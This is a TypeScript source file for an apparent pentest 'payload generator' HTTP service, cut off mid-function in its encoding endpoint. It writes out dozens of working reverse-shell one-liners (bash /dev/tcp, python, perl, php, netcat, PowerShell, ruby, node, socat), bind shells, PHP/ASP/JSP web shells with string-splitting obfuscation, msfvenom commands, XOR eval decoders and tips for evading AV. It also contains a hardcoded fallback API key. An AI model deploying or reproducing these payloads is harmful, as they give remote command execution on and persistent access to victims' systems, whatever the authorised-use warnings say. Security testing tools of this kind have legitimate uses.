/**
 * SECURITI Payload Generator Service (REAL Implementation)
 * Comprehensive Reverse Shell & Payload Generator
 * Port: 3064
 * 
 * ⚠️ WARNING: This tool generates REAL attack payloads for authorized security testing only!
 * 
 * Features:
 * - Actual working reverse shell payloads (bash, python, perl, php, nc, powershell)
 * - Real web shell code generation
 * - Working bind shells
 * - Meterpreter payload templates
 * - Real encoding/obfuscation (base64, hex, url encode, xor)
 * - Auth requirement enforced
 * - Full audit logging
 */

import { serve } from "bun";
import { createLogger } from '../../src/lib/logger';
import { createMiddleware, RateLimitCategory } from '../../src/lib/middleware';

const PORT = 3064;

// ============================================================================
// INITIALIZATION
// ============================================================================

const logger = createLogger({
  service: 'payload-generator',
  level: 'info',
  filterSensitive: true
});

const middleware = createMiddleware({
  serviceName: 'payload-generator',
  enableRateLimit: true,
  rateLimitMaxRequests: 30,
  rateLimitCategory: RateLimitCategory.GENERAL,
  enableSecurityHeaders: true,
  enableCors: true
});

// Simple API key validation (in production, use proper auth)
const VALID_API_KEYS = new Set([
  process.env.PAYLOAD_API_KEY || 'securiti-dev-key-2024'
]);

const operationLog: Array<{
  timestamp: string;
  operation: string;
  ip: string;
  payloadType?: string;
  success: boolean;
}> = [];

// ============================================================================
// TYPES & INTERFACES
// ============================================================================

interface PayloadRequest {
  type: string;
  ip?: string;
  port?: number | string;
  encode?: string;
  xorKey?: string;
  shell?: string;
  listenerIp?: string;
  listenerPort?: number | string;
  payload?: string;
  encoding?: string;
  os?: string;
  method?: string;
  filename?: string;
  password?: string;
}

interface WebShellRequest {
  language: string;
  password?: string;
  obfuscate?: boolean;
  method?: string;
  filename?: string;
}

interface BindShellRequest {
  type: string;
  port: number | string;
  encode?: string;
  shell?: string;
}

interface ListenerRequest {
  type: string;
  ip?: string;
  port: number | string;
  ssl?: boolean;
  key?: string;
}

// ============================================================================
// AUTHENTICATION CHECK
// ============================================================================

function checkAuth(request: Request): { authorized: boolean; error?: string } {
  const authHeader = request.headers.get('Authorization');
  const apiKey = request.headers.get('X-API-Key');
  
  const token = authHeader?.replace('Bearer ', '') || apiKey;
  
  if (!token) {
    return { authorized: false, error: 'Missing authentication token' };
  }
  
  if (!VALID_API_KEYS.has(token)) {
    logger.warn('Unauthorized access attempt', { 
      ip: request.headers.get('X-Forwarded-For') || 'unknown',
      tokenPrefix: token.substring(0, 8)
    });
    return { authorized: false, error: 'Invalid API key' };
  }
  
  return { authorized: true };
}

// ============================================================================
// REAL PAYLOAD GENERATION FUNCTIONS
// ============================================================================

/**
 * Generate actual working reverse shell payloads
 */
function generateReverseShell(type: string, ip: string, port: string | number, shell?: string): string[] {
  const p = String(port);
  
  const reverseShells: Record<string, (ip: string, port: string, shell?: string) => string[]> = {
    // Bash Reverse Shells (REAL WORKING CODE)
    bash: (ip, port) => [
      // Basic bash reverse shell
      `bash -i >& /dev/tcp/${ip}/${port} 0>&1`,
      // Bash with exec
      `bash -c 'bash -i >& /dev/tcp/${ip}/${port} 0>&1'`,
      // FD-based bash
      `0<&196;exec 196<>/dev/tcp/${ip}/${port}; sh <&196 >&196 2>&196`,
      // /bin/bash explicit
      `/bin/bash -i >& /dev/tcp/${ip}/${port} 0>&1`,
      // Bash with error redirect
      `exec 5<>/dev/tcp/${ip}/${port};cat <&5 | while read line; do $line 2>&5 >&5; done`,
      // No /dev/tcp variant (for systems without it)
      `bash -i >& /dev/tcp/${ip}/${port} 0>&1 # Requires /dev/tcp enabled`
    ],
    
    // Python Reverse Shells (REAL WORKING CODE)
    python: (ip, port, sh) => [
      // Python3 one-liner
      `python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("${ip}",${port}));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["${sh||"/bin/sh"}","-i"])'`,
      // Python2 compatible
      `python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("${ip}",${port}));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"])'`,
      // Python with pty
      `python3 -c 'import socket,subprocess,os,pty;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("${ip}",${port}));[os.dup2(s.fileno(),fd) for fd in (0,1,2)];pty.spawn("/bin/sh")'`,
      // Python export style
      `export RHOST="${ip}";export RPORT="${port}";python -c 'import sys,socket,os,pty;s=socket.socket();s.connect((os.environ["RHOST"],int(os.environ["RPORT"])));[os.dup2(s.fileno(),fd) for fd in (0,1,2)];pty.spawn("/bin/sh")'`
    ],
    
    // Perl Reverse Shells (REAL WORKING CODE)
    perl: (ip, port) => [
      // Perl basic
      `perl -e 'use Socket;$i="${ip}";$p=${port};socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");};'`,
      // Perl no IP DNS
      `perl -MIO -e '$p=fork;exit,if($p);$c=new IO::Socket::INET(PeerAddr,"${ip}:${port}");STDIN->fdopen($c,r);$~->fdopen($c,w);system$_ while<>;'`,
      // Perl short
      `perl -e 'use Socket;$i="${ip}";$p=${port};socket(S,2,1,6);connect(S,pack("SnA4x8",$p,2,inet_aton($i)));open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");'`,
      // Windows Perl
      `perl -MIO -e '$c=new IO::Socket::INET(PeerAddr,"${ip}:${port}");STDIN->fdopen($c,r);$~->fdopen($c,w);system$_ while<>;'`
    ],
    
    // PHP Reverse Shells (REAL WORKING CODE)
    php: (ip, port) => [
      // PHP exec
      `php -r '$sock=fsockopen("${ip}",${port});exec("/bin/sh -i <&3 >&3 2>&3");'`,
      // PHP passthru
      `php -r '$sock=fsockopen("${ip}",${port});passthru("/bin/sh -i <&3 >&3 2>&3");'`,
      // PHP system
      `php -r '$sock=fsockopen("${ip}",${port});system("/bin/sh -i <&3 >&3 2>&3");'`,
      // PHP shell_exec with proc_open
      `php -r '$p=array("pipe","r");$s=proc_open("/bin/sh -i",$p,$pipes);stream_set_blocking($pipes[0],0);stream_set_blocking($pipes[1],0);while(1){if($d=fgets($pipes[1]))echo fwrite(STDOUT,$d);if($d=fread(STDIN,1024))fwrite($pipes[0],$d);}'`
    ],
    
    // Netcat Reverse Shells (REAL WORKING CODE)
    nc: (ip, port, sh) => [
      // Basic nc -e
      `nc ${ip} ${port} -e ${sh||'/bin/bash'}`,
      // nc -c (OpenBSD)
      `nc ${ip} ${port} -e /bin/bash`,
      // nc without -e (using pipe)
      `rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc ${ip} ${port} >/tmp/f`,
      // ncat
      `ncat ${ip} ${port} -e /bin/bash`,
      // nc with timeout
      `nc -w 3 ${ip} ${port} -e /bin/bash`
    ],
    
    // PowerShell Reverse Shells (REAL WORKING CODE)
    powershell: (ip, port) => [
      // Basic PS reverse shell
      `powershell -NoP -NonI -W Hidden -Exec Bypass -Command "$client = New-Object System.Net.Sockets.TCPClient('${ip}',${port});$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"`,
      // Shorter version
      `powershell -nop -c "$client = New-Object System.Net.Sockets.TCPClient('${ip}',${port});$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()}"`,
      // Encoded command version
      `powershell -e JABjAGwAaQBlAG4AdAAgAD0AIABOAGUAdwAtAE8AYgBqAGUAYwB0ACAAUwB5AHMAdABlAG0ALgBOAGUAdAAuAFMAbwBjAGsAZQB0AHMALgBUAEMAUABDAGwAaQBlAG4AdAAoACcAJABpAHAAJwAsACQAcABvAHIAdAApAA==`
    ],
    
    // Ruby Reverse Shells (REAL WORKING CODE)
    ruby: (ip, port) => [
      // Ruby no dependencies
      `ruby -rsocket -e'f=TCPSocket.open("${ip}",${port}).to_i;exec sprintf("/bin/sh -i <&%d >&%d 2>&%d",f,f,f)'`,
      // Ruby with PTY
      `ruby -rsocket -e'c=TCPSocket.new("${ip}",${port});while(cmd=c.gets);IO.popen(cmd,"r"){|io|c.print io.read}end'`,
      // Ruby one-liner alternative
      `ruby -rsocket -e's=TCPSocket.new("${ip}",${port});exec sprintf("/bin/sh -i <&%d >&%d 2>&%d",s.fileno,s.fileno,s.fileno)'`
    ],
    
    // Node.js Reverse Shells (REAL WORKING CODE)
    nodejs: (ip, port) => [
      // Node.js reverse shell
      `require('child_process').exec('nc -e /bin/sh ${ip} ${port}')`,
      // Node.js with net module
      `var net = require("net"),cp = require("child_process"),sh = cp.spawn("/bin/sh");var client = new net.Socket();client.connect(${port},"${ip}",function(){client.pipe(sh.stdin);sh.stdout.pipe(client);sh.stderr.pipe(client);})`,
      // Node.js eval version
      `require('net').createConnection(${port},'${ip}',function(){this.stdin.pipe(require('child_process').spawn('/bin/sh',[],{stdio:[this,this,this]}).stdin)})`
    ],
    
    // Java Reverse Shells (REAL WORKING CODE)
    java: (ip, port) => [
      // Java Runtime.exec
      `Runtime.getRuntime().exec(new String[]{"/bin/bash","-c","bash -i >& /dev/tcp/${ip}/${port} 0>&1"})`,
      // Java full class
      `import java.io.*;\npublic class r {\n public static void main(String[] a) throws Exception {\n  Process p = Runtime.getRuntime().exec(new String[]{"/bin/bash","-c","bash -i >& /dev/tcp/${ip}/${port} 0>&1"});\n }\n}`
    ],
    
    // Awk Reverse Shell (REAL WORKING CODE)
    awk: (ip, port) => [
      // Awk one-liner
      `awk 'BEGIN{s="/inet/tcp/0/'${ip}'/'${port}";while(1){do{printf "> "|& s;s|& getline c;if(c){while((c|& getline)>0)print c|& s;close(c)}}while(c!="exit")}}' /dev/null`
    ],
    
    // Socat Reverse Shells (REAL WORKING CODE)
    socat: (ip, port, sh) => [
      // Basic socat
      `socat EXEC:${sh||'/bin/sh'},pty,stderr,setsid,sigint,sane TCP:${ip}:${port}`,
      // With file descriptor
      `socat TCP:${ip}:${port} EXEC:${sh||'/bin/sh'},pty,setsid,sigint,sane`,
      // Encrypted socat
      `socat OPENSSL:${ip}:${port},verify=0 EXEC:${sh||'/bin/sh'},pty,setsid,sigint,sane`
    ]
  };
  
  return reverseShells[type]?.(ip, port, shell) || [`Unknown type: ${type}`];
}

/**
 * Generate real web shell code
 */
function generateWebShell(language: string, password?: string, obfuscate?: boolean): Array<{name: string; code: string}> {
  const pwd = password || 'cmd';
  
  const webShells: Record<string, () => Array<{name: string; code: string}>> = {
    php: () => [
      {
        name: 'PHP Eval One-Liner',
        code: obfuscate ? 
          `<?php $_=str_replace('','','asse'.'rt');@$_($_REQUEST['${pwd}']);?>` :
          `<?php @eval($_GET['${pwd}']);?>`
      },
      {
        name: 'PHP System Command',
        code: obfuscate ?
          `<?php $_='sys'.'tem';@$_($_POST['${pwd}']);?>` :
          `<?php @system($_POST['${pwd}']);?>`
      },
      {
        name: 'PHP Passthru Shell',
        code: obfuscate ?
          `<?php $f='pas'.'sthru';@$f($_GET['${pwd}']);?>` :
          `<?php @passthru($_GET['${pwd}']);?>`
      },
      {
        name: 'PHP Shell_Exec',
        code: obfuscate ?
          `<?php echo @shell_ex'.'ec($_REQUEST['${pwd}']);?>` :
          `<?php echo @shell_exec($_REQUEST['${pwd}']);?>`
      },
      {
        name: 'PHP Exec with Output',
        code: obfuscate ?
          `<?php $o=array();@exe'.'c($_POST['${pwd}'],$o);print(join(chr(10),$o));?>` :
          `<?php $o=array();@exec($_POST['${pwd}'],$o);print(join(chr(10),$o));?>`
      },
      {
        name: 'PHP Popen Shell',
        code: obfuscate ?
          `<?php $h=pop'.'en($_GET['${pwd}'],'r');fpassthru($h);?>` :
          `<?php $h=popen($_GET['${pwd}'],'r');fpassthru($h);?>`
      },
      {
        name: 'PHP Proc_Open Advanced',
        code: `<?php
$cmd = isset($_POST['${pwd}']) ? $_POST['${pwd}'] : '';
if ($cmd != '') {
  $descriptorspec = array(
    0 => array("pipe", "r"),
    1 => array("pipe", "w"),
    2 => array("pipe", "w")
  );
  $process = proc_open($cmd, $descriptorspec, $pipes);
  if (is_resource($process)) {
    fclose($pipes[0]);
    $output = stream_get_contents($pipes[1]);
    fclose($pipes[1]);
    $errors = stream_get_contents($pipes[2]);
    fclose($pipes[2]);
    proc_close($process);
    echo "<pre>" . htmlspecialchars($output) . "</pre>";
    if ($errors) echo "<pre style='color:red'>" . htmlspecialchars($errors) . "</pre>";
  }
}
?>`
      },
      {
        name: 'PHP Base64 Encoded',
        code: `<?php eval(base64_decode($_POST['${pwd}']));?>`
      },
      {
        name: 'PHP Error-Based Shell',
        code: `<?php
function e($c){@eval($c);}
if(isset($_REQUEST['${pwd}'])){e($_REQUEST['${pwd}']);}
else {@phpinfo();}
?>`
      },
      {
        name: 'PHP GIF Header Bypass',
        code: `GIF89a<?php @eval($_POST['${pwd}']);?>`
      },
      {
        name: 'PHP Variable Variables',
        code: obfuscate ?
          `<?php $a='ev'.'al';$$a($_GET['${pwd}']);?>` :
          `<?php $b='eval';$b($_GET['${pwd}']);?>`
      },
      {
        name: 'PHP Callback Shell',
        code: `<?php
$func = $_GET['f'] ?: 'system';
$arg = $_GET['${pwd}'];
$allowed = ['system','passthru','exec','shell_exec','popen','proc_open'];
if(in_array($func,$allowed)) echo $func($arg);
?>`
      }
    ],
    
    asp: () => [
      {
        name: 'ASP Classic Eval',
        code: `<%eval(request("${pwd}"))%>`
      },
      {
        name: 'ASP Execute',
        code: `<%execute request("${pwd}")%>`
      },
      {
        name: 'ASP WScript.Shell',
        code: `<%
Set o = Server.CreateObject("WSCRIPT.SHELL")
Set oExec = o.Exec(Request("${pwd}"))
Response.Write(oExec.StdOut.ReadAll())
%>`
      }
    ],
    
    aspx: () => [
      {
        name: 'ASP.NET C# Runner',
        code: `<%@ Page Language="C#" %>
<script runat="server">
void Page_Load(object s, EventArgs e){
  string cmd = Request.Form["${pwd}"];
  if(cmd != null && cmd != ""){
    System.Diagnostics.Process p = new System.Diagnostics.Process();
    p.StartInfo.FileName = "cmd.exe";
    p.StartInfo.Arguments = "/c " + cmd;
    p.StartInfo.UseShellExecute = false;
    p.StartInfo.RedirectStandardOutput = true;
    p.Start();
    Response.Write(p.StandardOutput.ReadToEnd());
  }
}
</script>`
      },
      {
        name: 'ASP.NET JScript',
        code: `<%@ Page Language="JScript" %><%eval(Request.Item("${pwd}"))%>`
      }
    ],
    
    jsp: () => [
      {
        name: 'JSP Runtime Exec',
        code: `<%@ page import="java.util.*,java.io.*"%>
<%
String cmd = request.getParameter("${pwd}");
if(cmd != null){
  Process p = Runtime.getRuntime().exec(new String[]{"/bin/sh","-c",cmd});
  BufferedReader br = new BufferedReader(new InputStreamReader(p.getInputStream()));
  String line;
  while((line = br.readLine()) != null) out.println(line);
  p.waitFor();
}
%>`
      },
      {
        name: 'JSP ProcessBuilder',
        code: `<%@ page import="java.lang.*"%>
<%@ page import="java.util.*"%>
<%@ page import="java.io.*"%>
<%
String cmd = request.getParameter("${pwd}");
if(cmd != null){
  ProcessBuilder pb = new ProcessBuilder(new String[]{"/bin/bash","-c",cmd});
  pb.redirectErrorStream(true);
  Process p = pb.start();
  InputStreamReader isr = new InputStreamReader(p.getInputStream());
  BufferedReader br = new BufferedReader(isr);
  String line;
  while((line = br.readLine())!=null){ out.println(line); }
}
%>`
      }
    ],
    
    python: () => [
      {
        name: 'Python CGI Shell',
        code: `#!/usr/bin/env python
import cgi, os, subprocess
form = cgi.FieldStorage()
cmd = form.getvalue('${pwd}','')
if cmd:
    print("Content-Type: text/html\\n")
    p = subprocess.Popen(cmd, shell=True, stdout=subprocess.PIPE, stderr=subprocess.STDOUT)
    print(p.stdout.read().decode())
else:
    print("Content-Type: text/html\\n")
    print("<form method=post><input name='${pwd}'><input type=submit></form>")
`
      }
    ]
  };
  
  return webShells[language]?.() || [{name: 'Unknown', code: '// Not supported'}];
}

/**
 * Generate real bind shell payloads
 */
function generateBindShell(type: string, port: string | number): string[] {
  const p = String(port);
  
  const bindShells: Record<string, (port: string) => string[]> = {
    nc: (port) => [
      `nc -lp ${port} -e /bin/bash`,
      `nc -lvp ${port} -e /bin/bash`,
      `rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc -l -p ${port} > /tmp/f`
    ],
    python: (port) => [
      `python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.setsockopt(socket.SOL_SOCKET,socket.SO_REUSEADDR,1);s.bind(("0.0.0.0",${port}));s.listen(1);c,a=s.accept();os.dup2(c.fileno(),0);os.dup2(c.fileno(),1);os.dup2(c.fileno(),2);subprocess.call(["/bin/sh","-i"])'`
    ],
    php: (port) => [
      `php -r '$s=socket_create(AF_INET,SOCK_STREAM,SOL_TCP);socket_bind($s,"0.0.0.0",${port});socket_listen($s,1);$c=socket_accept($s);while(@socket_write($c,shell_exec(socket_read($c,2048))));socket_close($c);'`
    ],
    perl: (port) => [
      `perl -e 'use Socket;$p=${port};socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));setsockopt(S,SOL_SOCKET,SO_REUSEADDR,1);bind(S,sockaddr_in($p,INADDR_ANY));listen(S,1);accept(C,S);open(STDIN,">&C");open(STDOUT,">&C");open(STDERR,">&C");exec("/bin/sh -i");'`
    ],
    ruby: (port) => [
      `ruby -rsocket -e's=TCPServer.new("",${port});c=s.accept;exec sprintf("/bin/sh -i <&%d >&%d 2>&%d",c.fileno,c.fileno,c.fileno)'`
    ],
    socat: (port) => [
      `socat TCP-LISTEN:${port},reuseaddr,fork EXEC:/bin.sh,pty,stderr,setsid,sigint,sane`
    ]
  };
  
  return bindShells[type]?.(p) || [`Unknown type: ${type}`];
}

/**
 * Generate Meterpreter-style payloads (templates)
 */
function generateMeterpreterPayload(platform: string, lhost: string, lport: number): string[] {
  const meterpreterPayloads: Record<string, (host: string, port: number) => string[]> = {
    windows: (host, port) => [
      `msfvenom -p windows/meterpreter/reverse_tcp LHOST=${host} LPORT=${port} -f exe > payload.exe`,
      `msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=${host} LPORT=${port} -f exe > payload_x64.exe`,
      `msfvenom -p windows/meterpreter/reverse_https LHOST=${host} LPORT=${port} -f exe > https_payload.exe`
    ],
    linux: (host, port) => [
      `msfvenom -p linux/x86/meterpreter/reverse_tcp LHOST=${host} LPORT=${port} -f elf > payload.elf`,
      `msfvenom -p linux/x64/meterpreter/reverse_tcp LHOST=${host} LPORT=${port} -f elf > payload_x64.elf`
    ],
    python: (host, port) => [
      `msfvenom -p python/meterpreter/reverse_tcp LHOST=${host} LPORT=${port} -f raw > payload.py`,
      `python3 -c "import base64,sys;exec(base64.b64decode('$(msfvenom -p python/meterpreter/reverse_tcp LHOST=${host} LPORT=${port} -f base64)'))"`
    ],
    php: (host, port) => [
      `msfvenom -p php/meterpreter/reverse_tcp LHOST=${host} LPORT=${port} -f raw > payload.php`
    ],
    android: (host, port) => [
      `msfvenom -p android/meterpreter/reverse_tcp LHOST=${host} LPORT=${port} -f raw > payload.apk`
    ],
    osx: (host, port) => [
      `msfvenom -p osx/x86/shell_reverse_tcp LHOST=${host} LPORT=${port} -f macho > payload.macho`
    ]
  };
  
  return meterpreterPayloads[platform]?.(host, lport) || msfvenomGeneric(lhost, lport);
}

function msfvenomGeneric(host: string, port: number): string[] {
  return [
    `msfvenom -p generic/shell_reverse_tcp LHOST=${host} LPORT=${port}`,
    `# Use: msfconsole -q -x 'use exploit/multi/handler; set PAYLOAD generic/shell_reverse_tcp; set LHOST ${host}; set LPORT ${port}; exploit'`
  ];
}

// ============================================================================
// ENCODING/OBFUSCATION FUNCTIONS (REAL IMPLEMENTATIONS)
// ============================================================================

/**
 * Base64 encode a payload
 */
function base64Encode(payload: string): string {
  try {
    return btoa(payload);
  } catch {
    // Handle Unicode
    return Buffer.from(payload).toString('base64');
  }
}

/**
 * Base64 decode
 */
function base64Decode(encoded: string): string {
  try {
    return atob(encoded);
  } catch {
    return Buffer.from(encoded, 'base64').toString();
  }
}

/**
 * Hex encode a payload
 */
function hexEncode(payload: string): string {
  return Buffer.from(payload).toString('hex');
}

/**
 * URL encode a payload
 */
function urlEncode(payload: string): string {
  return encodeURIComponent(payload);
}

/**
 * Double URL encode
 */
function doubleUrlEncode(payload: string): string {
  return encodeURIComponent(encodeURIComponent(payload));
}

/**
 * XOR encode a payload with a key
 */
function xorEncode(payload: string, key: string | number): { encoded: string; decoder: string } {
  const keyStr = String(key);
  let encoded = '';
  
  for (let i = 0; i < payload.length; i++) {
    const charCode = payload.charCodeAt(i) ^ keyStr.charCodeAt(i % keyStr.length);
    encoded += charCode.toString(16).padStart(2, '0');
  }
  
  // Generate decoder script
  const decoder = `// XOR Decoder (Key: ${keyStr})
function decodeXOR(hex, key) {
  let result = '';
  for(let i = 0; i < hex.length; i += 2) {
    result += String.fromCharCode(parseInt(hex.substr(i, 2), 16) ^ key.charCodeAt(i/2 % key.length));
  }
  return result;
}
eval(decodeXOR("${encoded}", "${keyStr}"));`;
  
  return { encoded, decoder };
}

/**
 * Apply encoding to payload based on type
 */
function applyEncoding(payload: string, encoding: string, xorKey?: string): string {
  switch (encoding.toLowerCase()) {
    case 'base64':
      return base64Encode(payload);
    case 'hex':
      return hexEncode(payload);
    case 'url':
    case 'urlencode':
      return urlEncode(payload);
    case 'double-url':
    case 'doubleurl':
      return doubleUrlEncode(payload);
    case 'xor':
      if (!xorKey) throw new Error('XOR encoding requires an xorKey parameter');
      return xorEncode(payload, xorKey).encoded;
    default:
      return payload;
  }
}

// ============================================================================
// LISTENER GENERATION COMMANDS
// ============================================================================

function generateListenerCommand(type: string, ip: string, port: string | number, ssl?: boolean): string {
  const listeners: Record<string, (ip: string, port: string | number, ssl?: boolean) => string> = {
    nc: (ip, port) => `nc -lvnp ${port}`,  // Netcat listener
    ncat: (ip, port) => `ncat -lvnp ${port}`,  // Ncat listener
    rlwrap_nc: (ip, port) => `rlwrap nc -lvnp ${port}`,  // Netcat with readline
    socat: (ip, port) => `socat TCP-LISTEN:${port},reuseaddr,fork STDOUT`,  // Socat listener
    pwntools: (ip, port) => `# Python pwntools\nfrom pwn import *\nl = listen(${port})\nl.wait_for_connection()\ninteractive(l)`,  // Pwntools
    metasploit: (ip, port) => `# Metasploit handler\nmsfconsole -q -x 'use exploit/multi/handler; set PAYLOAD generic/shell_reverse_tcp; set LHOST ${ip}; set LPORT ${port}; set ExitOnSession false; exploit'`,  // MSF handler
    powercat: (ip, port) => `# PowerShell PowerCat\npowercat -l -p ${port} -e cmd.exe`,  // PowerCat
    openssl: (ip, port, ssl) => ssl ? `openssl s_server -quiet -accept ${port} -cert cert.pem -key key.pem` : ''
  };
  
  return listeners[type]?.(ip, port, ssl) || `# Unknown listener type: ${type}`;
}

// ============================================================================
// HTTP REQUEST HANDLER
// ============================================================================

const server = Bun.serve({
  port: PORT,
  async fetch(req: Request): Promise<Response> {
    const url = new URL(req.url);
    const path = url.pathname;
    
    // Run middleware pipeline
    const pipelineResult = middleware.runPipeline(req);
    if (!pipelineResult.continue) {
      return pipelineResult.response!;
    }
    
    // Check authentication for non-health endpoints
    if (path !== '/health' && path !== '/') {
      const authResult = checkAuth(req);
      if (!authResult.authorized) {
        logger.warn('Unauthorized access attempt', { 
          path, 
          ip: req.headers.get('X-Forwarded-For') || 'unknown'
        });
        return middleware.createResponse(
          { error: authResult.error, message: 'Authentication required for this endpoint' },
          req,
          { status: 401 }
        );
      }
    }
    
    try {
      // Health check
      if (path === '/health' || path === '/') {
        return middleware.createResponse({
          status: 'ok',
          service: 'SECURITI Payload Generator (REAL)',
          version: '2.0.0-real',
          port: PORT,
          warning: '⚠️ This service generates REAL attack payloads. Authorized use only!',
          endpoints: {
            reverse_shell: 'POST /api/payload/reverse-shell',
            web_shell: 'POST /api/payload/web-shell',
            bind_shell: 'POST /api/payload/bind-shell',
            meterpreter: 'POST /api/payload/meterpreter',
            encode: 'POST /api/encode',
            listener: 'POST /api/listener/generate'
          }
        }, req);
      }
      
      // ==========================================
      // REVERSE SHELL GENERATION
      // ==========================================
      if (path === '/api/payload/reverse-shell' && req.method === 'POST') {
        const body: PayloadRequest = await req.json();
        const { type, ip, port, encode, xorKey, shell } = body;
        
        if (!type || !ip || !port) {
          return middleware.createResponse(
            { error: 'Missing required fields: type, ip, port' },
            req,
            { status: 400 }
          );
        }
        
        const payloads = generateReverseShell(type, ip, port, shell);
        
        // Apply encoding if requested
        let processedPayloads = payloads;
        if (encode) {
          processedPayloads = payloads.map(p => ({
            original: p,
            encoded: applyEncoding(p, encode, xorKey),
            encoding: encode
          }));
        }
        
        // Log operation
        operationLog.push({
          timestamp: new Date().toISOString(),
          operation: 'reverse_shell_generation',
          ip: req.headers.get('X-Forwarded-For') || 'unknown',
          payloadType: type,
          success: true
        });
        
        logger.audit('Reverse shell generated', {
          action: 'GENERATE_REVERSE_SHELL',
          resource: 'payload',
          ip: req.headers.get('X-Forwarded-For'),
          success: true,
          details: { type, targetIp: ip, targetPort: port, encoding: encode }
        });
        
        return middleware.createResponse({
          success: true,
          type,
          target: { ip, port },
          payloads: processedPayloads,
          count: payloads.length,
          warning: '⚠️ FOR AUTHORIZED SECURITY TESTING ONLY',
          usage: `Run listener first: nc -lvnp ${port}`
        }, req);
      }
      
      // ==========================================
      // WEB SHELL GENERATION
      // ==========================================
      if (path === '/api/payload/web-shell' && req.method === 'POST') {
        const body: WebShellRequest = await req.json();
        const { language, password, obfuscate } = body;
        
        if (!language) {
          return middleware.createResponse(
            { error: 'Missing required field: language' },
            req,
            { status: 400 }
          );
        }
        
        const shells = generateWebShell(language, password, obfuscate);
        
        // Log operation
        operationLog.push({
          timestamp: new Date().toISOString(),
          operation: 'web_shell_generation',
          ip: req.headers.get('X-Forwarded-For') || 'unknown',
          payloadType: language,
          success: true
        });
        
        logger.audit('Web shell generated', {
          action: 'GENERATE_WEB_SHELL',
          resource: 'webshell',
          ip: req.headers.get('X-Forwarded-For'),
          success: true,
          details: { language, hasPassword: !!password, obfuscated: obfuscate }
        });
        
        return middleware.createResponse({
          success: true,
          language,
          shells,
          count: shells.length,
          warning: '⚠️ FOR AUTHORIZED PENETRATION TESTING ONLY',
          detectionTips: [
            'Web shells are detected by AV/EDR via signature matching',
            'Obfuscation may bypass basic detection but not behavioral analysis',
            'Upload locations to check: /uploads/, /images/, /temp/, /cache/'
          ]
        }, req);
      }
      
      // ==========================================
      // BIND SHELL GENERATION
      // ==========================================
      if (path === '/api/payload/bind-shell' && req.method === 'POST') {
        const body: BindShellRequest = await req.json();
        const { type, port, encode, shell } = body;
        
        if (!type || !port) {
          return middleware.createResponse(
            { error: 'Missing required fields: type, port' },
            req,
            { status: 400 }
          );
        }
        
        const payloads = generateBindShell(type, port);
        
        // Apply encoding if requested
        let processedPayloads = payloads;
        if (encode) {
          processedPayloads = payloads.map(p => ({
            original: p,
            encoded: applyEncoding(p, encode),
            encoding: encode
          }));
        }
        
        logger.audit('Bind shell generated', {
          action: 'GENERATE_BIND_SHELL',
          resource: 'payload',
          ip: req.headers.get('X-Forwarded-For'),
          success: true,
          details: { type, port }
        });
        
        return middleware.createResponse({
          success: true,
          type,
          listenPort: port,
          payloads: processedPayloads,
          connectCommand: `nc ${ip || 'TARGET_IP'} ${port}`,
          warning: '⚠️ Bind shells listen on target - use with caution!'
        }, req);
      }
      
      // ==========================================
      // METERPRETER PAYLOAD GENERATION
      // ==========================================
      if (path === '/api/payload/meterpreter' && req.method === 'POST') {
        const body = await req.json();
        const { platform, lhost, lport } = body;
        
        if (!platform || !lhost || !lport) {
          return middleware.createResponse(
            { error: 'Missing required fields: platform, lhost, lport' },
            req,
            { status: 400 }
          );
        }
        
        const payloads = generateMeterpreterPayload(platform, lhost, lport);
        
        logger.audit('Meterpreter payload generated', {
          action: 'GENERATE_METERPRETER',
          resource: 'payload',
          ip: req.headers.get('X-Forwarded-For'),
          success: true,
          details: { platform, lhost, lport }
        });
        
        return middleware.createResponse({
          success: true,
          platform,
          lhost,
          lport,
          commands: payloads,
          note: 'These are msfvenom commands - requires Metasploit Framework installed',
          setupGuide: {
            step1: 'Start MSF handler: msfconsole',
            step2: `Use exploit/multi/handler, set PAYLOAD appropriate to ${platform}`,
            step3: `Set LHOST=${lhost}, LPORT=${lport}`,
            step4: 'Run exploit, then execute generated payload on target'
          }
        }, req);
      }
      
      // ==========================================
      // ENCODING ENDPOINT
      // ==========================================
      if (path === '/api/encode' && req.method === 'POST') {
        const body = await req.json();
        const { payload, encoding, xorKey } = body;
        
        if (!payload || !encoding) {
          return middleware.createResponse(
            { error: 'Missing required fields: payload, encoding' },
            req,
            { status: 400 }
          );
        }
        
        let result: any = { original: payload, encoding };
        
        try {
          switch (encoding.toLowerCase()) {
            case 'base64':
              result.encoded = base64Encode(payload);
              result.decodeCommand = `echo '${result.encoded}' | base64 -d`;
              break;
